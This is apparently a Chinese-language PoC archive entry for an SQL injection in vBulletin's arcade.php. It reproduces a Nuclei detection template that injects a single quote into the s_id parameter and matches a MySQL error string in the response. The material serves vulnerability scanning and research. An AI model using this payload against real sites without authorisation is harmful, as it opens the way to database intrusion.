---
title: 'arcade-php-sqli: Arcade.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: arcade
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/arcade-php-sqli.yaml
biupoc_url: https://poc.biu.life/ti/oPuZtVepM2DCttBG-pXndkS6y0_V-iMl6AfKX0s4S1xp_eXGpk-0TAxx6w4isFonAw-jFVv8HGb38aHYYQ4
references:
- https://www.exploit-db.com/exploits/29604
- https://s4e.io/tools/arcade-php-sql-injection
- https://docs.escape.tech/documentation/reference/vulnerabilities/arcade_php_sqli/
- https://nvd.nist.gov/vuln/detail/CVE-2008-0770
- https://exchange.xforce.ibmcloud.com/vulnerabilities/58184
- https://www.exploit-db.com/exploits/12416
- https://www.cve.org/CVERecord?id=CVE-2010-1661
---

# arcade-php-sqli: Arcade.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oPuZtVepM2DCttBG-pXndkS6y0_V-iMl6AfKX0s4S1xp_eXGpk-0TAxx6w4isFonAw-jFVv8HGb38aHYYQ4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：arcade
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The arcade.php script is vulnerable to SQL injection. By exploiting this vulnerability, an attacker can manipulate the SQL queries executed by the script, potentially gaining unauthorized access to the database.

## PoC

```yaml
id: arcade-php-sqli

info:
  name: Arcade.php - SQL Injection
  author: MaStErChO
  severity: high
  description: |
    The arcade.php script is vulnerable to SQL injection. By exploiting this vulnerability, an attacker can manipulate the SQL queries executed by the script, potentially gaining unauthorized access to the database.
  reference:
    - https://www.exploit-db.com/exploits/29604
    - https://github.com/OWASP/vbscan/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: arcade,php,vbulletin,sqli,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/arcade.php?act=Arcade&do=stats&comment=a&s_id=1'"

    host-redirects: true
    max-redirects: 3
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "mySQL query error"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100abc2db9a695e350524673b69d7ddcf734952048ca336424e2992014b17fe9c09022100e9202bfdc3e85b7ebbaf6bd3f79ac062f6f77be0bf781c53af6bd23f15b25da5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_arcade-php-sqli-arcade-php-sql-injection.yaml`](../../pocs/2025/2025_arcade-php-sqli-arcade-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/arcade-php-sqli.yaml
- https://www.exploit-db.com/exploits/29604
- https://s4e.io/tools/arcade-php-sql-injection
- https://docs.escape.tech/documentation/reference/vulnerabilities/arcade_php_sqli/
- https://nvd.nist.gov/vuln/detail/CVE-2008-0770
- https://exchange.xforce.ibmcloud.com/vulnerabilities/58184
- https://www.exploit-db.com/exploits/12416
- https://www.cve.org/CVERecord?id=CVE-2010-1661
